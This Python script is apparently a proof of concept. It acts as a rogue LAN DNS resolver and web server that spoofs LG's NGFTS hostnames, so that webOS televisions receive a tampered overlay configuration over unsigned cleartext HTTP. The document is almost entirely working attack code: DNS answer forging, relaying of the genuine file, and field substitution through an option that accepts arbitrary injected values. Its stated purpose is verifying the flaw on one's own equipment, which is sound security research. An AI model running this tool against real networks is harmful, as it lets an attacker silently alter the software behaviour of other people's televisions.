#!/usr/bin/env python3
"""Substitute the NGFTS overlay configuration that LG webOS TVs fetch over cleartext HTTP.

/usr/sbin/livepick-plus fetches its overlay configuration from

    http://<aic|qt|qt2>-ngfts.lge.com/fts/gftsDownload.lge
        ?biz_code=LGSHOPPING&func_code=DATA
        &file_path=/lgshopping/data/lgshopping_overlay_<video|food>_service[_v1].json

over plain HTTP, with no signature or hash. It stores the response in
/tmp/livepickplus/ and parses it. webOS 11.2.0 builds use the _v1 names.
Whoever answers DNS for the television's LAN decides which server answers
that request.

The attacker position is the LAN resolver: a rogue DHCP server, a compromised
router, or any resolver the television was given. This script is that
resolver plus the web server the redirected names point at:

  * DNS on UDP --dns-port (53): A records for the NGFTS names point to
    --serve-ip; every other query is forwarded verbatim to --upstream, so the
    television keeps working.
  * HTTP on TCP --http-port (80): the first request for each file_path is
    relayed once to the real NGFTS server to obtain LG's own file as a
    baseline. Every request is then answered with that file with one field
    changed (--field) and a nonce added under the key pocNonce. By default
    the field is captureInterval, or overlayType if captureInterval is
    absent. The baseline and the served body are saved in --outdir.

The script does not trigger the fetch; the television fetches on its own
schedule: when livepick-plus starts, and again when the configuration's
refresh period ends. Leave it running for --duration seconds.

--verify-cmd is optional and for verification only. It names a command that
runs one shell command on the television (for example "ssh root@TV"). At the
end, the script searches /tmp/livepickplus/ on the television for the nonce,
which shows that the device stored the substituted bytes.

Binding ports 53 and 80 needs root or CAP_NET_BIND_SERVICE on this host.

Exit status: 0 a substituted body was served (and, with --verify-cmd, the
nonce was found on the television); 1 otherwise; 2 usage error.
Standard library only. Run it only on a network and television you own or
may test.
"""

import argparse
import http.client
import http.server
import json
import os
import random
import secrets
import shlex
import socket
import socketserver
import struct
import subprocess
import sys
import threading
import time
import urllib.parse

DEFAULT_HOSTS = ("aic-ngfts.lge.com", "qt-ngfts.lge.com", "qt2-ngfts.lge.com")
FIELD_ORDER = ("captureInterval", "overlayType", "appLogConfig", "noticeBarText")


# ----------------------------------------------------------------- DNS -----
def parse_qname(pkt, pos):
    labels = []
    while True:
        n = pkt[pos]
        if n == 0:
            return ".".join(labels).lower(), pos + 1
        if n & 0xC0:
            raise ValueError("compressed name in question")
        labels.append(pkt[pos + 1:pos + 1 + n].decode("ascii", "replace"))
        pos += 1 + n


def encode_qname(name):
    out = b""
    for label in name.strip(".").split("."):
        out += bytes([len(label)]) + label.encode()
    return out + b"\x00"


def dns_answer(query, qend, ip):
    tid = query[:2]
    flags = 0x8180  # response, RD, RA, NOERROR
    question = query[12:qend]
    header = tid + struct.pack(">HHHHH", flags, 1, 1 if ip else 0, 0, 0)
    if not ip:
        return header + question
    rr = b"\xc0\x0c" + struct.pack(">HHIH", 1, 1, 30, 4) + socket.inet_aton(ip)
    return header + question + rr


def dns_query(name, server, timeout=3.0):
    """Resolve NAME to an IPv4 address through SERVER (used for the relay)."""
    tid = random.randint(0, 0xFFFF)
    pkt = struct.pack(">HHHHHH", tid, 0x0100, 1, 0, 0, 0) + encode_qname(name) + struct.pack(">HH", 1, 1)
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
        s.settimeout(timeout)
        s.sendto(pkt, (server, 53))
        resp, _ = s.recvfrom(4096)
    an = struct.unpack(">H", resp[6:8])[0]
    _, pos = parse_qname(resp, 12)
    pos += 4
    for _ in range(an):
        if resp[pos] & 0xC0:
            pos += 2
        else:
            _, pos = parse_qname(resp, pos)
        rtype, _cls, _ttl, rdlen = struct.unpack(">HHIH", resp[pos:pos + 10])
        pos += 10
        if rtype == 1 and rdlen == 4:
            return socket.inet_ntoa(resp[pos:pos + 4])
        pos += rdlen
    raise OSError("no A record for %s from %s" % (name, server))


class DnsHandler(socketserver.BaseRequestHandler):
    def handle(self):
        data, sock = self.request
        cfg = self.server.cfg
        try:
            qname, qend = parse_qname(data, 12)
            qtype = struct.unpack(">H", data[qend:qend + 2])[0]
            qend += 4
        except (ValueError, IndexError, struct.error):
            return
        if qname in cfg["hosts"]:
            ip = cfg["serve_ip"] if qtype == 1 else None
            cfg["log"]("[dns] %s %s type %d -> %s" % (self.client_address[0], qname, qtype,
                                                    ip or "no record"))
            sock.sendto(dns_answer(data, qend, ip), self.client_address)
            return
        try:
            with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as up:
                up.settimeout(3.0)
                up.sendto(data, (cfg["upstream"], 53))
                resp, _ = up.recvfrom(4096)
            sock.sendto(resp, self.client_address)
        except OSError:
            pass


class ThreadingUDPServer(socketserver.ThreadingMixIn, socketserver.UDPServer):
    allow_reuse_address = True
    daemon_threads = True


# ---------------------------------------------------------------- HTTP -----
def change_field(obj, field, value):
    """Set the first occurrence of FIELD anywhere in OBJ. Returns the old value or a sentinel."""
    if isinstance(obj, dict):
        if field in obj:
            old = obj[field]
            obj[field] = value
            return old
        children = list(obj.values())
    elif isinstance(obj, list):
        children = obj
    else:
        return KeyError
    for c in children:
        old = change_field(c, field, value)
        if old is not KeyError:
            return old
    return KeyError


def pick_field(obj, wanted):
    if wanted != "auto":
        return wanted
    text = json.dumps(obj)
    for f in FIELD_ORDER:
        if '"%s"' % f in text:
            return f
    return None


def substituted_value(field, old):
    if isinstance(old, bool):
        return not old
    if isinstance(old, (int, float)):
        return old + 7 if old != 0 else 7
    if isinstance(old, str) and old.isdigit():
        return str(int(old) + 7)
    if isinstance(old, str):
        return old + "-poc"
    return "poc"


def make_http_handler(cfg):
    class Handler(http.server.BaseHTTPRequestHandler):
        def do_GET(self):
            url = urllib.parse.urlsplit(self.path)
            host = (self.headers.get("Host") or "").split(":")[0].lower()
            q = urllib.parse.parse_qs(url.query)
            fpath = (q.get("file_path") or [""])[0]
            cfg["log"]("[http] %s GET Host=%s %s file_path=%s UA=%s" % (
                self.client_address[0], host, url.path, fpath, self.headers.get("User-Agent")))
            if not url.path.endswith("gftsDownload.lge"):
                self._send(404, b"not found\n", "text/plain")
                return
            body = cfg["served"].get(fpath)
            if body is None:
                body = self._build(host if host in cfg["hosts"] else cfg["hosts"][0], fpath)
            if body is None:
                self._send(502, b"baseline unavailable\n", "text/plain")
                return
            cfg["hits"].append(fpath)
            self._send(200, body, "application/json")

        def _build(self, host, fpath):
            try:
                ip = dns_query(host, cfg["upstream"])
                conn = http.client.HTTPConnection(ip, 80, timeout=15)
                conn.request("GET", self.path, headers={"Host": host,
                             "User-Agent": self.headers.get("User-Agent", "")})
                resp = conn.getresponse()
                base = resp.read()
                conn.close()
            except OSError as exc:
                cfg["log"]("[relay] %s: %s" % (host, exc))
                return None
            tag = fpath.strip("/").replace("/", "_") or "root"
            with open(os.path.join(cfg["outdir"], tag + ".baseline"), "wb") as f:
                f.write(base)
            cfg["log"]("[relay] baseline %s: HTTP %d, %d bytes" % (fpath, resp.status, len(base)))
            try:
                obj = json.loads(base)
            except ValueError:
                cfg["log"]("[relay] baseline is not JSON; serving it with the nonce appended")
                body = base + b"\n" + cfg["nonce"].encode()
            else:
                field = pick_field(obj, cfg["field"])
                if field:
                    old = change_field(obj, field, None)
                    if old is KeyError:
                        cfg["log"]("[subst] field %s not present" % field)
                    else:
                        new = cfg["value"] if cfg["value"] is not None else substituted_value(field, old)
                        change_field(obj, field, new)
                        cfg["log"]("[subst] %s: %s -> %s" % (field, json.dumps(old)[:80],
                                                             json.dumps(new)[:80]))
                if isinstance(obj, dict):
                    obj["pocNonce"] = cfg["nonce"]
                body = json.dumps(obj).encode()
            with open(os.path.join(cfg["outdir"], tag + ".served"), "wb") as f:
                f.write(body)
            cfg["served"][fpath] = body
            return body

        def _send(self, code, body, ctype):
            self.send_response(code)
            self.send_header("Content-Type", ctype)
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def log_message(self, *_a):
            return

    return Handler


def main():
    ap = argparse.ArgumentParser(
        description="LAN resolver and web server that substitute the NGFTS overlay "
                    "configuration an LG webOS TV fetches over cleartext HTTP.")
    ap.add_argument("--serve-ip", required=True, metavar="ADDR",
                    help="address of this host as the television reaches it")
    ap.add_argument("--upstream", required=True, metavar="ADDR",
                    help="resolver to forward every other query to")
    ap.add_argument("--hosts", nargs="+", default=list(DEFAULT_HOSTS), metavar="NAME")
    ap.add_argument("--dns-port", type=int, default=53, metavar="PORT")
    ap.add_argument("--http-port", type=int, default=80, metavar="PORT")
    ap.add_argument("--field", default="auto", metavar="NAME",
                    help="field to change; auto picks the first of %s present" %
                         ", ".join(FIELD_ORDER))
    ap.add_argument("--value", metavar="JSON", help="new value as JSON (default: derived)")
    ap.add_argument("--outdir", default=".", metavar="DIR")
    ap.add_argument("--duration", type=float, default=600.0, metavar="S")
    ap.add_argument("--verify-cmd", metavar="CMD",
                    help="verification only: command that runs one shell command on "
                         "the television, e.g. 'ssh root@TV'")
    args = ap.parse_args()

    os.makedirs(args.outdir, exist_ok=True)
    nonce = "poc" + secrets.token_hex(8)
    logf = open(os.path.join(args.outdir, "requests.log"), "a")
    lock = threading.Lock()

    def log(line):
        stamp = time.strftime("%H:%M:%S")
        with lock:
            print("%s %s" % (stamp, line), flush=True)
            logf.write("%s %s\n" % (stamp, line))
            logf.flush()

    cfg = {"hosts": [h.lower() for h in args.hosts], "serve_ip": args.serve_ip,
           "upstream": args.upstream, "field": args.field,
           "value": json.loads(args.value) if args.value else None,
           "outdir": args.outdir, "nonce": nonce, "served": {}, "hits": [], "log": log}
    try:
        dns = ThreadingUDPServer(("0.0.0.0", args.dns_port), DnsHandler)
        web = http.server.ThreadingHTTPServer(("0.0.0.0", args.http_port), make_http_handler(cfg))
    except OSError as exc:
        print("[-] cannot bind DNS %d / HTTP %d: %s" % (args.dns_port, args.http_port, exc))
        return 2
    dns.cfg = cfg
    for srv in (dns, web):
        threading.Thread(target=srv.serve_forever, daemon=True).start()
    log("[*] nonce %s; redirecting %s to %s; forwarding the rest to %s"
        % (nonce, " ".join(cfg["hosts"]), args.serve_ip, args.upstream))
    try:
        time.sleep(args.duration)
    except KeyboardInterrupt:
        pass
    dns.shutdown()
    web.shutdown()

    found = None
    if args.verify_cmd:
        remote = "grep -rl %s /tmp/livepickplus/ 2>/dev/null || echo NOT-FOUND" % nonce
        try:
            out = subprocess.run(shlex.split(args.verify_cmd) + [remote], capture_output=True,
                                 text=True, timeout=30).stdout.strip()
        except (OSError, subprocess.SubprocessError) as exc:
            out = "verify command failed: %s" % exc
        found = bool(out) and "NOT-FOUND" not in out and "failed" not in out
        log("[verify] files under /tmp/livepickplus/ holding the nonce: %s" % out)

    served = len(cfg["hits"])
    log("[=] substituted bodies served: %d" % served)
    ok = served > 0 and found is not False
    print("[PASS]" if ok else "[FAIL]",
          "a substituted configuration was served" if ok else
          "no substituted configuration was served, or the nonce was not found")
    return 0 if ok else 1


if __name__ == "__main__":
    sys.exit(main())
